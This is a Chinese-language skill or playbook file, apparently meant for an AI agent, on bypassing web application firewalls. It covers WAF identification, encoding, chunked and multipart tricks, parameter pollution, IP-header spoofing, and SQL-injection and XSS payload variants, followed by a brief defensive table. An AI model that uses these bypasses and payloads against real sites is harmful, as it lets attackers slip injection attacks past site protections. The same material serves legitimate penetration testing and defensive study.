---
name: waf-bypass-techniques
description: >-
  WAF 绕过——Web 应用防火墙拦截注入 payload（SQLi、XSS、RCE）时用，含 WAF 识别、编码/分块/协议层绕过与产品矩阵。
category: web
layer: technique
tags: [technique, web, waf]
---

# 技能：WAF 绕过技术——规避剧本

> **加载判据**：涵盖 WAF 识别、通用绕过类别（编码、协议滥用、HTTP/2、参数污染）以及决策树。

## 1. 阶段 0——识别 WAF

在绕过之前，先搞清楚你面对的是什么。

### 1.1 工具

| 工具 | 用途 |
|---|---|
| `wafw00f target.com` | 从响应头/行为指纹识别 WAF 厂商 |
| `nmap --script=http-waf-detect` | 用于 WAF 检测的 NSE 脚本 |
| 手工检查响应头 | `Server`, `X-CDN`, `X-Cache`, `cf-ray` (Cloudflare), `x-sucuri-id`, `x-akamai-*` |

### 1.2 行为指纹识别

```
1. 发送良性请求 → 记录基线响应（状态、头、响应体大小）
2. 发送明显攻击：/?q=<script>alert(1)</script>
3. 比较：403？自定义拦截页？重定向？连接重置？
4. 拦截页内容暴露 WAF："Cloudflare"、"Access Denied (Imperva)"、"ModSecurity"
5. 若为透明代理：检查响应时间差异（WAF 会增加延迟）
```## 2. 通用绕过类别

### 2.1 编码绕过

| 技术 | 示例 | 可绕过 |
|---|---|---|
| URL 编码 | `%3Cscript%3E` | 基础字符串匹配 |
| 双重 URL 编码 | `%253Cscript%253E` | 只解码一次的 WAF，应用解码两次 |
| Unicode 编码 | `%u003Cscript%u003E` | IIS 特有的 Unicode 规范化 |
| HTML 实体 | `&#60;script&#62;` 或 `&#x3c;script&#x3e;` | 不做 HTML 实体解码的 WAF |
| 十六进制编码（SQL） | `0x756E696F6E` = `union` | 匹配 SQL 关键字的 WAF |
| 八进制编码 | `\74script\76` | 少见但部分解析器支持 |
| 超长 UTF-8 | `%C0%BC`（`<` 的无效编码） | 宽松处理 UTF-8 的旧版解析器 |
| 混合大小写 | `SeLeCt`, `uNiOn` | 区分大小写的规则匹配 |
| 空字节 | `sel%00ect` | 在空字节处停止解析的 WAF |

### 2.2 分块传输编码

将 payload 拆分到多个 HTTP 块中，使任何单个块都不含被阻断的模式：

```http
POST /search HTTP/1.1
Transfer-Encoding: chunked

3
sel
3
ect
1
 
4
from
0

```

检查完整请求体的 WAF 可能在匹配前不会重组分块。

### 2.3 HTTP/2 二进制格式绕过

HTTP/2 以二进制 HPACK 编码帧传输头。部分 WAF 只在降级到 HTTP/1.1 后才检查：

- 头名可包含 HTTP/1.1 中非法的字符
- 伪头（`:method`、`:path`）可绕过基于头的 WAF 规则
- H2 → H1 降级可能引入请求走私（见 [request-smuggling](../request-smuggling/SKILL.md)）

### 2.4 HTTP 参数污染（HPP）

不同服务器对重复参数的处理方式不同：

| 服务器 | `?a=1&a=2` 的行为 |
|---|---|
| PHP/Apache | 最后一个值：`a=2` |
| ASP.NET/IIS | 拼接：`a=1,2` |
| Python/Flask | 第一个值：`a=1` |
| Node.js/Express | 数组：`a=[1,2]` |

WAF 检查 `a=1`（良性），应用使用 `a=2`（恶意）。或组合：`a=sel&a=ect` → ASP.NET 看到 `a=sel,ect`。

### 2.5 IP 源伪造（绕过基于 IP 的规则）

部分 WAF/应用信任这些头作为客户端 IP：

```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
Forwarded: for=127.0.0.1
```

用例：WAF 将内网 IP 列入白名单，或对不同来源使用不同规则集。

### 2.5a 宽字节引号转义（PHP + MySQL GBK）

当应用使用 `addslashes` / `mysql_real_escape_string` 对输入转义，而连接字符集为 GBK 却声明为 UTF-8 时，前置的 `%df` 会吞掉转义反斜杠并重新构成有效引号：

```
name=d4rkwind%df\' or sleep(3)-- -
```

先证明字符集不匹配（将错误/延迟与不含 `%df` 的对照组比较）；不要在猜测的字符集上直接跑 tamper 套件。

### 2.6 路径规范化技巧

| 技术 | 示例 | 效果 |
|---|---|---|
| 点段 | `/./admin` 或 `/../target/admin` | WAF 与应用看到的路径不同 |
| 双斜杠 | `//admin` | 部分规范化器会折叠，WAF 可能不会 |
| 路径 URL 编码 | `/%61dmin` | WAF 看到编码形式，应用解码 |
| 路径中的空字节 | `/admin%00.jpg` | 旧版：应用在空字节处截断，WAF 看到 .jpg |
| 反斜杠（IIS） | `/admin\..\/secret` | IIS 将 `\` 视为 `/` |
| 尾部点/空格 | `/admin.` 或 `/admin%20` | 操作系统级规范化（Windows） |
| 分号（Tomcat） | `/admin;jsessionid=x` | Tomcat 剥离 `;` 之后的内容，WAF 可能不会 |

### 2.7 Content-Type 操纵

WAF 常有针对特定格式的解析器。切换 Content-Type 可绕过规则：

```
默认：  Content-Type: application/x-www-form-urlencoded  → WAF 解析参数
切换：   Content-Type: application/json  → WAF 可能不解析 JSON body
切换：   Content-Type: multipart/form-data  → WAF 可能不检查所有部分
切换：   Content-Type: text/xml  → WAF 预期 XML，payload 用其他格式
```

**技巧**：若应用同时接受 JSON 和 form-urlencoded，使用 JSON——WAF 的 JSON 检查规则通常较弱。

### 2.8 Multipart 边界滥用

```http
Content-Type: multipart/form-data; boundary=----WAFBypass

------WAFBypass
Content-Disposition: form-data; name="q"

<script>alert(1)</script>
------WAFBypass--
```

变体：超长边界字符串、含特殊字符的边界、缺失最终边界、嵌套 multipart。

### 2.9 换行与空白注入

```sql
-- SQL 关键字拆分
SEL
ECT * FROM users

-- SQL 注释插入
SEL/**/ECT * FR/**/OM users
UN/**/ION SEL/**/ECT 1,2,3

-- 用 Tab/垂直制表符作为分隔符
SELECT\t*\tFROM\tusers
```

### 2.10 关键字拆分与替代语法

| 被阻断 | 替代方案 |
|---|---|
| `UNION SELECT` | `UNION ALL SELECT`, `UNION DISTINCT SELECT` |
| `OR 1=1` | `OR 2>1`, `OR 'a'='a'`, `||1` |
| `<script>` | `<svg/onload=alert(1)>`, `<img src=x onerror=alert(1)>` |
| `alert(1)` | `prompt(1)`, `confirm(1)`, `print()` (Chrome) |
| `eval()` | `Function('code')()`, `setTimeout('code',0)` |
| `' OR '1'='1` | `' OR 1-- -`, `'\|\|'1` |
| `SLEEP(5)` | `BENCHMARK(5000000,SHA1('x'))`, `pg_sleep(5)` |
## 3. 协议层绕过技术

### 3.1 请求行滥用

```http
GET /path?q=attack HTTP/1.1    ← WAF 检查
```

对比：

```http
GET http://target.com/path?q=attack HTTP/1.1   ← 绝对 URI：部分 WAF 会漏掉路径
```

### 3.2 通过 CRLF 注入头

若 WAF 检查原始头，而应用处理注入的头：

```
X-Custom: value\r\nX-Forwarded-For: 127.0.0.1
```

### 3.3 连接状态绕过

```
1. 通过 WAF 建立连接（正常请求）
2. 在同一 keep-alive 连接上发送攻击请求
3. 部分 WAF 对同一连接中的后续请求减少检查
```## 4. WAF 绕过决策树

```
payload 被 WAF 阻断？
├── 识别 WAF（wafw00f、响应头、拦截页）
│
├── 尝试编码绕过
│   ├── 对 payload 做 URL 编码 → 仍被阻断？
│   ├── 双重 URL 编码 → 仍被阻断？
│   ├── Unicode/超长 UTF-8 → 仍被阻断？
│   ├── 混合大小写关键字 → 仍被阻断？
│   └── HTML 实体（针对 XSS）→ 仍被阻断？
│
├── 尝试协议层绕过
│   ├── 切换 Content-Type（JSON、multipart、XML）
│   │   └── 应用接受替代格式？ → 重发 payload
│   ├── HTTP 参数污染（重复参数）
│   ├── 用分块传输编码拆分 payload
│   ├── 若可用则直接走 HTTP/2（二进制帧绕过）
│   └── 请求行：绝对 URI 格式
│
├── 尝试基于路径的绕过
│   ├── 路径规范化（/./path、//path、;param）
│   ├── 换用其他 HTTP 方法（POST vs PUT vs PATCH）
│   └── 寻找提供相同功能的替代端点
│
├── 尝试 payload 变形
│   ├── SQL：注释（/**/）、替代函数、十六进制字面量
│   ├── XSS：替代标签/事件、JS 模板字面量
│   ├── RCE：通配符滥用、字符串拼接、变量展开
│   └── 查阅 WAF_PRODUCT_MATRIX.md 获取厂商特定变形
│
├── 尝试 IP 源绕过
│   ├── 伪造 X-Forwarded-For / True-Client-IP
│   ├── 直接访问源站（绕过 CDN）
│   └── 寻找源站 IP（Shodan、历史 DNS、邮件头）
│
└── 尝试请求走私以完全跳过 WAF
    └── 见 ../request-smuggling/SKILL.md
```## 5. 常见错误与技巧提示

1. **用真实利用来测试绕过，而不只是看 200 OK**：WAF 可能返回 200 但静默剥离 payload。
2. **WAF 常有大小限制**：超大请求体（视 WAF 而定 >8KB–128KB）可能完全绕过检查。
3. **限速 ≠ WAF**：收到 429 是限速，不是 payload 阻断。需要不同的绕过方式。
4. **CDN 缓存**：若 WAF 位于 CDN 层，缓存响应在后续请求中会绕过 WAF。先用干净请求投毒缓存，再利用缓存。
5. **直接访问源站**：若找到 CDN/WAF 背后的源站 IP，直接连接——WAF 被完全绕过。
6. **Multipart 文件上传字段**：WAF 常跳过 multipart 上传中文件内容的检查——若会被反射，可将 payload 嵌入文件名或文件内容。
## 6. 防御视角

| 措施 | 备注 |
|---|---|
| WAF + 应用层输入校验 | WAF 只是一层，不是根治方案 |
| 参数化查询 | 无论有无 WAF 都能消除 SQLi |
| CSP + 输出编码 | 无论有无 WAF 都能消除 XSS |
| 定期更新 WAF 规则 | 厂商签名滞后于新绕过手法 |
| 默认拒绝，而非黑名单 | 白名单允许合法输入模式 |
| 记录并告警 WAF 拦截 | 绕过尝试可在日志中看到 |
